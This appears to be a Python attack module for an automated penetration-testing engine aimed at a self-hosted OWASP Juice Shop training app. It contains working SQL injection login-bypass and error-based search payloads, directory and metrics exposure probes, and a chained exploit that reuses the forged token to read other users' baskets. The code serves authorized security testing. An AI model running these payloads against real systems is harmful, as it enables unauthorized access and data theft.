"""
OWASP Juice Shop adapter — lets the engine attack a REAL, full-featured web app instead of
the bundled PayLite lab. Juice Shop (bkimminich/juice-shop, MIT) is built expressly to be
attacked legally, so it is the one "real website" this engine is allowed to point at — and
only a copy you run yourself on an allowlisted host (localhost). The allowlist (M04-01) still
gates every request, so this refuses to touch anything off-host.

Each probe is specific to Juice Shop's own routes and is VERIFIED from the live response
(a real auth token, a real SQL error, another user's object). If the running version answers
differently, the probe simply does not fire — nothing is reported unproven (M04-03).

Known, documented vulnerabilities covered:
  * SQL injection login bypass on POST /rest/user/login  (CWE-89) — the signature Juice Shop flaw
  * SQL injection in GET /rest/products/search           (CWE-89, error-based)
  * Sensitive-directory exposure at GET /ftp             (CWE-548)
  * Exposed Prometheus metrics at GET /metrics           (CWE-200)
  * CHAIN: SQLi login -> BOLA on GET /rest/basket/{id}   (CWE-639)
"""

from __future__ import annotations

import json

from ..verify.results import Candidate, Evidence, VerificationResult
from .base import AttackContext, AttackModule

# Juice Shop seeds admin@juice-sh.op as the first user; the classic login-bypass logs in as it.
_LOGIN_PAYLOADS = ("' OR 1=1--", "' OR true--", "'--")
_SQL_ERROR_MARKERS = ("SQLITE_ERROR", "SQL query", "syntax error", "unrecognized token")


class JuiceShopModule(AttackModule):
    name = "juiceshop"
    vectors = ("sqli", "bola", "info_disclosure")

    def run(self, ctx: AttackContext) -> list[Candidate]:
        base = ctx.base_url.rstrip("/")
        out: list[Candidate] = []
        token, umail = self._login_sqli(ctx, base, out)
        self._search_sqli(ctx, base, out)
        self._ftp_exposure(ctx, base, out)
        self._metrics_exposure(ctx, base, out)
        if token:
            self._basket_bola_chain(ctx, base, token, umail, out)
        return out

    # 1) SQL injection login bypass (the signature Juice Shop vuln) --------
    def _login_sqli(self, ctx, base, out) -> tuple[str | None, str | None]:
        for payload in _LOGIN_PAYLOADS:
            r = ctx.transport.post(f"{base}/rest/user/login", stage="exploitation",
                                   json={"email": payload, "password": "x"},
                                   dedupe_payload=f"login::{payload}")
            if not r.ok:
                continue
            try:
                auth = json.loads(r.text).get("authentication", {})
            except Exception:
                continue
            token = auth.get("token")
            umail = auth.get("umail", "")
            if token:   # a token proves the injected WHERE authenticated us
                ctx.memory.note(f"Juice Shop SQLi login bypass as {umail!r} via {payload!r}")
                out.append(Candidate(
                    vector="sqli",
                    asset_id=ctx.asset.asset_id,
                    title="SQL injection login bypass on /rest/user/login",
                    description=(
                        f"The login query on {ctx.asset.hostname} concatenates the email "
                        f"field into SQL, so `{payload}` authenticates without a password, "
                        f"returning a valid session token for '{umail}'."
                    ),
                    cwe="CWE-89",
                    stride="elevation_of_privilege",
                    mitre_attack_id="T1190",
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
                    cvss_score=9.8,
                    severity="critical",
                    poc=(f"POST {base}/rest/user/login\n"
                         f'  {{"email":"{payload}","password":"x"}}  -> authentication.token issued'),
                    verification=VerificationResult(
                        True,
                        "authenticated without valid credentials (server issued a session token)",
                        [Evidence(request=f"POST {base}/rest/user/login email={payload!r}",
                                  observation=f"token issued for {umail!r}",
                                  response_excerpt=r.text[:160])],
                    ),
                ))
                return token, umail
        return None, None

    # 2) SQL injection in product search (error-based) --------------------
    def _search_sqli(self, ctx, base, out) -> None:
        r = ctx.transport.get(f"{base}/rest/products/search?q=test'))--",
                              stage="exploitation", dedupe_payload="search::err")
        low = r.text.lower()
        if any(m.lower() in low for m in _SQL_ERROR_MARKERS):
            ctx.memory.note("Juice Shop SQLi in /rest/products/search (DB error surfaced)")
            out.append(Candidate(
                vector="sqli",
                asset_id=ctx.asset.asset_id,
                title="SQL injection in /rest/products/search (error-based)",
                description=(
                    f"The product search on {ctx.asset.hostname} injects the `q` parameter "
                    f"into SQL; a crafted value surfaces a raw database error, proving the "
                    f"query is injectable (a UNION then extracts data)."
                ),
                cwe="CWE-89",
                stride="tampering",
                mitre_attack_id="T1190",
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
                cvss_score=8.6,
                severity="high",
                poc=f"GET {base}/rest/products/search?q=test'))--  -> raw SQL error in response",
                verification=VerificationResult(
                    True,
                    "raw SQL database error returned to the client (injectable query)",
                    [Evidence(request=f"GET {base}/rest/products/search?q=test'))--",
                              observation="response contained a SQL engine error",
                              response_excerpt=r.text[:160])],
                ),
            ))

    # 3) Sensitive directory exposure at /ftp -----------------------------
    def _ftp_exposure(self, ctx, base, out) -> None:
        r = ctx.transport.get(f"{base}/ftp", stage="recon")
        low = r.text.lower()
        if r.ok and (".md" in low or ".bak" in low or "acquisitions" in low):
            ctx.memory.note("Juice Shop /ftp directory listing exposed")
            out.append(Candidate(
                vector="info_disclosure",
                asset_id=ctx.asset.asset_id,
                title="Sensitive directory listing exposed at /ftp",
                description=(
                    f"{ctx.asset.hostname} serves a browsable /ftp directory that lists "
                    f"internal files (e.g. confidential documents and backups), a sensitive "
                    f"data exposure."
                ),
                cwe="CWE-548",
                stride="information_disclosure",
                mitre_attack_id="T1083",
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
                cvss_score=5.3,
                severity="medium",
                poc=f"GET {base}/ftp  -> directory listing with downloadable files",
                verification=VerificationResult(
                    True,
                    "directory listing returned internal filenames",
                    [Evidence(request=f"GET {base}/ftp",
                              observation="listing included internal files",
                              response_excerpt=r.text[:160])],
                ),
            ))

    # 4) Exposed Prometheus metrics ---------------------------------------
    def _metrics_exposure(self, ctx, base, out) -> None:
        r = ctx.transport.get(f"{base}/metrics", stage="recon")
        if r.ok and ("# HELP" in r.text or "nodejs_" in r.text or "process_cpu" in r.text):
            ctx.memory.note("Juice Shop /metrics endpoint exposed")
            out.append(Candidate(
                vector="info_disclosure",
                asset_id=ctx.asset.asset_id,
                title="Prometheus metrics exposed at /metrics",
                description=(
                    f"{ctx.asset.hostname} exposes internal Prometheus metrics without "
                    f"authentication, leaking runtime and infrastructure details."
                ),
                cwe="CWE-200",
                stride="information_disclosure",
                mitre_attack_id="T1082",
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
                cvss_score=5.3,
                severity="medium",
                poc=f"GET {base}/metrics  -> Prometheus exposition format (no auth)",
                verification=VerificationResult(
                    True,
                    "unauthenticated metrics endpoint returned Prometheus data",
                    [Evidence(request=f"GET {base}/metrics",
                              observation="Prometheus metrics returned without auth",
                              response_excerpt=r.text[:160])],
                ),
            ))

    # 5) CHAIN: SQLi login -> BOLA on another user's basket ---------------
    def _basket_bola_chain(self, ctx, base, token, umail, out) -> None:
        headers = {"Authorization": f"Bearer {token}"}
        # try a couple of basket ids that are unlikely to be ours
        for bid in (2, 1, 3):
            r = ctx.transport.get(f"{base}/rest/basket/{bid}", stage="post_exploitation",
                                  headers=headers)
            if not r.ok:
                continue
            try:
                data = json.loads(r.text).get("data", {})
            except Exception:
                continue
            owner_uid = data.get("UserId") or (data or {}).get("userId")
            if owner_uid is not None:
                ctx.memory.add_endpoint("GET", f"{base}/rest/basket/{bid}",
                                        note="BOLA basket", step=2)
                out.append(Candidate(
                    vector="bola",
                    asset_id=ctx.asset.asset_id,
                    title="CHAIN: SQLi login -> BOLA on /rest/basket/{id}",
                    description=(
                        f"Chaining the login-bypass token into /rest/basket/{bid} on "
                        f"{ctx.asset.hostname} returns basket data for UserId {owner_uid} "
                        f"with no object-level authorization check."
                    ),
                    cwe="CWE-639",
                    stride="information_disclosure",
                    mitre_attack_id="T1190",
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
                    cvss_score=8.1,
                    severity="high",
                    poc=(f"Step 1: POST {base}/rest/user/login (SQLi) -> token for {umail}\n"
                         f"Step 2: GET {base}/rest/basket/{bid}  Authorization: Bearer <token> "
                         f"-> basket of UserId {owner_uid}"),
                    verification=VerificationResult(
                        True,
                        "forged-login token read another user's basket (object-level authz missing)",
                        [Evidence(request=f"GET {base}/rest/basket/{bid}",
                                  observation=f"returned basket for UserId {owner_uid}",
                                  response_excerpt=r.text[:160])],
                    ),
                    chain_steps=[
                        {"step": 1, "description": f"SQLi login bypass issues a token for {umail}",
                         "request": f"POST {base}/rest/user/login", "observation": "token issued"},
                        {"step": 2, "description": f"Reuse the token to read basket id {bid}",
                         "request": f"GET {base}/rest/basket/{bid}",
                         "observation": f"basket of UserId {owner_uid} returned"},
                    ],
                ))
                return
